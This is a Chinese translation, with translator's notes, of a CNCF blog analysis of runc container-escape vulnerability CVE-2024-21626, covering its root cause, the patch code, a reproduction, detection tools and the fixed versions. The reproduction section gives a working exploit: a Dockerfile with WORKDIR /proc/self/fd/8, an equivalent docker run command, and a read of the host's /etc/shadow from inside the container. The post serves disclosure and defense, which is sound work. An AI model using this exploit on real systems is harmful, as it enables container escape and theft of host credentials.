# 拆解一个 CVE

> 原文标题：Anatomy of a CVE
> 原文链接：https://www.cncf.io/blog/2024/02/13/anatomy-of-a-cve/
> 发布日期：2024-02-13
> 原文作者：Simone Ragonesi、Sara Trappetti

---

## 核心要点

- 2023 年 11 月 20 日，Snyk Security Labs 的研究员 Rory McNamara 在容器基础设施的核心组件里发现 **4 个**可导致容器逃逸的漏洞；其中 `CVE-2024-21626` 由 runc 维护者于 **2024-01-31** 正式公告。
- 该漏洞的根因是 runc 在启动 `runc init` 时**泄漏了未设 `O_CLOEXEC` 的文件描述符**（含宿主机 `/sys/fs/cgroup` 的句柄），这个泄漏从 `v1.0.0-rc93` 就引入了，影响 runc `1.1.11` 及更早版本。
- 当 `process.cwd` 被设为 `/proc/self/fd/7/` 这类路径时，pid1 的工作目录会落在**宿主机的 mount namespace** 里，进程由此可以读遍宿主文件系统。
- 攻击面不止运行时：一个恶意 Dockerfile（`WORKDIR /proc/self/fd/8`）或恶意上游镜像就能构成攻击，**构建期与生产运行期都受影响**。
- 官方补丁做了两件事：启动前用 `utils.CloseExecFrom(3)` 把所有非 stdio 的 fd 标为 `O_CLOEXEC`；并在容器进程里新增 `verifyCwd()`，检测 cwd 是否跑到容器 mount namespace 之外。
- 修复版本：**runc 1.1.12、containerd 1.6.28、docker（buildkit 0.12.5 + moby 25.0.2）**；检测工具有 Snyk 的静态/动态 Leaky Vessels 检测器，以及 Falco 规则。

## 导读

这是一篇按「发现 → 原理 → 复现 → 缓解 → 修复」组织的漏洞解剖。作者选的是 2024 年初那批被 Snyk 称为 Leaky Vessels 的 runc / BuildKit 漏洞里影响最直接的 `CVE-2024-21626`，但它真正想讲的是：容器逃逸不一定靠内核提权，也可以只是**一个文件描述符没关干净，加上一个被符号链接骗过的工作目录**。文章给出了完整的复现配方——恶意 Dockerfile、`docker run -w /proc/self/fd/8`、以及容器内 `cat ../../../etc/shadow` 的实际输出——并落到可执行的修复清单上。读完你能判断自己的容器运行时版本是否受影响，也能理解为什么补丁要同时在「关 fd」和「校验 cwd」两侧下手。

---

深入剖析 Snyk 最近发现的 runc 容器逃逸漏洞

## 引言

在本文中，我们将**深入探究一个影响多种容器运行时的严重漏洞**。

几天前，[**Snyk**](https://snyk.io/) 的合作伙伴与订阅者收到了一封令人警觉的邮件，内容是关于**最近发现的一批容器逃逸漏洞**。

邮件称，**Snyk Security Labs 团队**近期识别并披露了**四个影响容器生态核心组件的漏洞**，它们可导致**容器逃逸**。

邮件正文中附有一篇 [Snyk 博客文章](https://snyk.io/blog/leaky-vessels-docker-runc-container-breakout-vulnerabilities/)的链接，其中解释了这些漏洞。为了让这个信息传播开、并确保每个人都能完整理解发生了什么、可以采取哪些反制措施，我们想深入剖析其中的主要发现并给出我们的要点。本文的主要焦点是已披露漏洞中的一个：**`CVE-2024-21626`**。

## 发生了什么？

Snyk Security Labs 团队的安全研究员 *Rory McNamara* 于 2023 年 11 月 20 日发现了容器基础设施核心组件中的四个漏洞，它们都允许容器逃逸。

发现与验证阶段一结束，**Security Labs 团队就启动了负责任披露流程**，通知了 Docker，Docker 又把其中一个漏洞转给了开源的 runc 安全组。

## 为什么这些 Docker 与 runc 容器逃逸漏洞如此重要？

我们先退一步，回到**云原生安全的基础**。

云原生安全的 4C 分层。来源：[https://kubernetes.io/docs/concepts/security/overview/](https://kubernetes.io/docs/concepts/security/overview/)

{{< figure src="/images/posts/cncf/710-anatomy-of-a-cve/02-four-cs.svg"
    caption="云原生安全的 4C：Cloud → Cluster → Container → Code。越往内层越脆弱，因此外层必须能在内层已被攻破时仍然拦住攻击者——CVE-2024-21626 恰好打穿了 Container 这层。" >}}

正如 Kubernetes 官方文档中「[云原生安全概览](https://kubernetes.io/docs/concepts/security/overview/)」一页所述，按照**纵深防御（defense in depth）**的安全思路，我们可以把安全理解成分层的（见上图）。

每一层都建立在它外面那一层之上，所以**你无法只靠在 Code 层做安全，来弥补基础层里糟糕的安全标准**。

借助这张图你可以很容易理解：**攻击者可以利用这些漏洞获得对底层基础设施的未授权访问**，进而可能访问操作系统上的任何数据——包括敏感数据——并发起进一步的攻击。

## 深入漏洞本身

[***runc***](https://github.com/opencontainers/runc) **的维护者于 2024 年 1 月 31 日正式公告了 `CVE-2024-21626` 漏洞**。

**通用漏洞披露（CVE）** 是一份**已公开披露的计算机安全漏洞目录**。

每个 CVE 都关联一个**唯一标识号**，即 **CVE ID**，以及一个**影响等级**——后者通常通过 [*CVSS*](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator) 框架计算。

来自厂商与研究者的安全公告会持续引用 CVE ID，从而让 IT 从业者能协调行动，对这些漏洞做优先级排序与修复，进而提升计算机系统的整体安全水平。

**这个特定的 CVE 能造成一次围绕 `WORKDIR` 指令的、依赖操作顺序的容器逃逸**，可以把攻击者直接带进底层宿主机操作系统。

问题在于，**runc 主要被其它更高层的容器软件使用**，比如 Docker。

攻击路径可以通过用一个恶意的 Dockerfile 或恶意上游镜像构建容器镜像来构成。**该漏洞同时潜在影响构建期与生产运行期环境。**

> 💡 **译注**：这里说的「构建期也中招」是这批漏洞里最容易被低估的部分。`WORKDIR /proc/self/fd/8` 这行指令在 `docker build` 阶段就会执行，而 BuildKit 的构建容器本身也是 runc 起的进程——也就是说，只要 CI 里跑了一次恶意 PR 的构建，宿主构建节点就可能已经被读走 `/etc/shadow`。所以修复不能只盯着生产集群，构建流水线的运行时版本同样要升。

**[SIGHUP](https://sighup.io/) 的云原生安全团队**迅速动员起来调查该漏洞，**并编写了一个简洁的概念验证来复现它**。

问题源自 runc 运行时对*文件描述符*的草率处理。

在 Linux 中，*文件描述符*是一个非负整数，用于在一个进程内唯一标识一个打开的文件。它本质上是一个抽象的标志或句柄，用来访问文件、套接字或其它输入/输出资源。文件描述符是类 Unix 操作系统里的基础概念，被用来表示进程的输入输出通道。

来自 runc 官方安全公告的原文：

> *在 runc 1.1.11 及更早版本中，若干文件描述符被无意间从 runc 内部泄漏进了 `runc init`，其中包括指向宿主机 `/sys/fs/cgroup` 的句柄（该泄漏引入于 v1.0.0-rc93）。如果容器被配置为把 `process.cwd` 设为 `/proc/self/fd/7/`（实际的 fd 编号会随 runc 中文件打开顺序而变化），产生的 pid1 进程的工作目录就会落在宿主机 mount namespace 中，于是被启动的进程可以访问整个宿主机文件系统。单凭这一点还不构成对 runc 的利用，但一个恶意镜像可以把任何看起来无害的非 `/` 路径做成指向 `/proc/self/fd/7/` 的符号链接，从而诱使用户启动一个其二进制可以访问宿主机文件系统的容器。*

观察 [*官方补丁*](https://github.com/opencontainers/runc/commit/02120488a4c0fc487d1ed2867e901eeed7ce8ecf) 能给我们更多线索。下面两段代码是补丁中最关键的改动之一。

第一段在启动 `runc init` 之前，把所有非 stdio 的打开文件标为 `O_CLOEXEC`，从源头上不让多余的文件被带进子进程：

```go
// Before starting "runc init", mark all non-stdio open files as O_CLOEXEC
// to make sure we don't leak any files into "runc init". Any files to be
// passed to "runc init" through ExtraFiles will get dup2'd by the Go
// runtime and thus their O_CLOEXEC flag will be cleared. This is some
// additional protection against attacks like CVE-2024-21626, by making
// sure we never leak files to "runc init" we didn't intend to.
if err := utils.CloseExecFrom(3); err != nil {
    return fmt.Errorf("unable to mark non-stdio fds as cloexec: %w", err)
}
if err := parent.start(); err != nil {
    return fmt.Errorf("unable to start container process: %w", err)
}
```

第二段在容器侧新增了 `verifyCwd()`，主动检测工作目录是否已跑到容器 mount namespace 根之外：

```go
// verifyCwd ensures that the current directory is actually inside the mount
// namespace root of the current process.
func verifyCwd() error {
    // getcwd(2) on Linux detects if cwd is outside of the roots of the
    // current mount namespace root, and in that case prefixes "(unreachable)"
    // to the returned string. glibc's getcwd(3) and Go's Getwd() both detect
    // when this happens and return ENOENT rather than returning a non-absolute
    // path. In both cases we can therefore easily detect if we have an invalid
    // cwd by checking the return value of getcwd(3). See getcwd(3) for more
    // details, and CVE-2024-21626 for the security issue that motivated this
    // check.
    //
    // We have to use unix.Getwd() here because os.Getwd() has a workaround for
    // $PWD which involves doing stat(.), which can fail if the current
    // directory is inaccessible to the container process.
    if wd, err := unix.Getwd(); errors.Is(err, unix.ENOENT) {
        return errors.New("current working directory is outside of container mount namespace root -- possible container breakout detected")
    } else if err != nil {
        return fmt.Errorf("failed to verify if current working directory is safe: %w", err)
    } else if !filepath.IsAbs(wd) {
        // We shouldn't ever hit this, but check just in case.
        return fmt.Errorf("current working directory is not absolute -- possible container breakout detected: cwd is %q", wd)
    }
    return nil
}
```

为了复现这个漏洞，我们用 *Vagrant* 临时开了一台虚拟机。虚拟机规格如下：

*OS*：`Ubuntu 23.04 x86_64`
*runc 版本*：`1.1.10`
*Docker 版本*：`24.0.7, build afdd53b`

接着，我们写出了能利用该漏洞的最简 Dockerfile：

恶意 Dockerfile

```dockerfile
FROM alpine:latest

# Exploit the vulnerability
WORKDIR /proc/self/fd/8

# runtime shell inside container
CMD ["/bin/sh"]
```

也可以不写 Dockerfile，直接执行下面这条对应命令：

*docker run -w /proc/self/fd/8 --name leaky-vessels --rm -it alpine:latest*

两种情况下，容器都会以交互模式启动，并给我们一个容器环境内的 shell。进入容器后，我们可以像这样访问宿主机文件系统：

容器逃逸

```
# cat ../../../etc/shadow | grep rago
rago:$6$VkGpCuSTtDWbUeDE$gXojzoP4Lyd…（余下为 SHA-512 加盐哈希，此处省略）…/:19482:0:99999:7:::
```

> 💡 **译注**：原文这里贴的是完整哈希值。之所以在这里截断，是因为哈希本身不影响对漏洞的理解——关键在于「容器内的一条 `grep` 命令读到了宿主机 `/etc/shadow`」这个事实，而不是那串字符。反过来说，这也说明了危害等级：`/etc/shadow` 是离线爆破的原料，拿到它意味着宿主用户口令可能被还原，而不是只能读点非敏感文件。

上面的输出就是宿主虚拟机上我们那个用户的 shadow 记录。我们成功复现了容器逃逸！

别忘了查看其它已发现漏洞的更多信息：[CVE-2024-21626](https://security.snyk.io/vuln?search=CVE-2024-21626)、[CVE-2024-23651](https://security.snyk.io/vuln?search=CVE-2024-23651)、[CVE-2024-23653](https://security.snyk.io/vuln?search=CVE-2024-23653)、[CVE-2024-23652](https://security.snyk.io/vuln?search=CVE-2024-23652)，分别对应 runc `process.cwd` 与 fd 泄漏导致的容器逃逸、BuildKit Mount Cache 竞态、BuildKit GRPC SecurityMode 权限检查、以及 BuildKit 构建期容器拆卸时的任意删除。

下图把这条利用链路串起来：

{{< figure src="/images/posts/cncf/710-anatomy-of-a-cve/01-breakout-chain.svg"
    caption="CVE-2024-21626 的利用链路：恶意镜像把 WORKDIR 指向 /proc/self/fd/8；runc 未设 O_CLOEXEC 的 fd 泄漏进 runc init；pid1 的 cwd 因此解析到宿主机 mount namespace 根；容器进程用 ../.. 就能读到宿主文件。" >}}

## 可以怎样缓解

[**Snyk**](https://snyk.io/) **很快发布了两款可用于识别该漏洞的工具**：一款对容器镜像做静态分析，另一款动态检查 Linux 内核运行时。

[***Leaky Vessels Static Detector***](https://github.com/snyk/leaky-vessels-static-detector) 用一些简单的规则与正则去检查镜像的 tarball 层，例如是否存在 `WORKDIR /proc/self/fd/[ID]` 这样的指令。

[***Leaky Vessels Dynamic Detector***](https://github.com/snyk/leaky-vessels-dynamic-detector) 使用 eBPF 挂钩 Linux 系统调用（例如 `chdir`、`mount`）以及 Docker daemon 的函数调用，把它们与 Docker 构建和容器进程关联起来，从而识别这些漏洞是否被利用。

**这两款工具都能无缝接入 CI/CD 流水线**，在部署之前识别容器镜像中的潜在漏洞与恶意内容；也可以部署到集群与构建系统中，主动检测并缓解运行时利用。

[***Falco***](https://falco.org/)：[Sysdig](https://sysdig.com/) 发表了一篇很有见地的[博客文章](https://sysdig.com/blog/exploitation-in-docker-and-kubernetes/)，说明 Falco 如何在这里发挥作用、帮助识别这些漏洞。文章里能找到识别与缓解所报告四个漏洞所需的全部规则。

> 💡 **译注**：静态检测与动态检测的分工值得注意。静态检测看的是**镜像层里的指令痕迹**（`WORKDIR /proc/self/fd/N`），能在镜像进集群之前拦住恶意镜像，但它抓不到「运行时才被符号链接骗过」的路径；动态检测靠 eBPF 看**实际发生的 `chdir`/`mount`**，能覆盖构建与运行两个阶段，代价是要在每个节点上驻留。两者叠加才是完整覆盖——这也是为什么文章把它们并列，而不是二选一。

## 可以怎样修复

各受影响容器运行时的维护者已经发布了修复该漏洞的更新，**这些更新是保持环境安全的必选项**。

以下是修复了该漏洞的部分软件版本：

- **runc：** 1.1.12
- **containerd：** 1.6.28
- **docker：** buildkit 0.12.5 和 moby 25.0.2

想更深入了解，**我们强烈推荐阅读 [*runc 官方安全公告*](https://github.com/opencontainers/runc/security/advisories/GHSA-xr7r-f8xq-vfvv)**。

---

## 总结

- **漏洞本质是「关漏了 fd」而不是「提权」**：runc 把未设 `O_CLOEXEC` 的宿主机 fd 一起带进了 `runc init`，泄漏自 `v1.0.0-rc93` 起就存在，属于长期潜伏的实现缺陷。
- **`WORKDIR` 是触发开关**：`process.cwd` 一旦指向 `/proc/self/fd/N`，pid1 的工作目录就落在宿主机 mount namespace 里，`../../..` 这种纯路径操作即可读宿主文件，不需要内核漏洞。
- **构建期同样是攻击面**：恶意 Dockerfile 在 `docker build` 阶段就能触发，因此 CI 构建节点的运行时版本与生产集群同等重要。
- **补丁是双保险**：`utils.CloseExecFrom(3)` 从源头阻止 fd 泄漏，`verifyCwd()` 在容器侧兜底检测 cwd 越界——只靠任何一侧都不够稳。
- **落地清单**：runc ≥ 1.1.12、containerd ≥ 1.6.28、buildkit ≥ 0.12.5、moby ≥ 25.0.2；检测侧用 Leaky Vessels 静态/动态检测器（可进 CI），运行侧用 Falco 规则做持续监控。
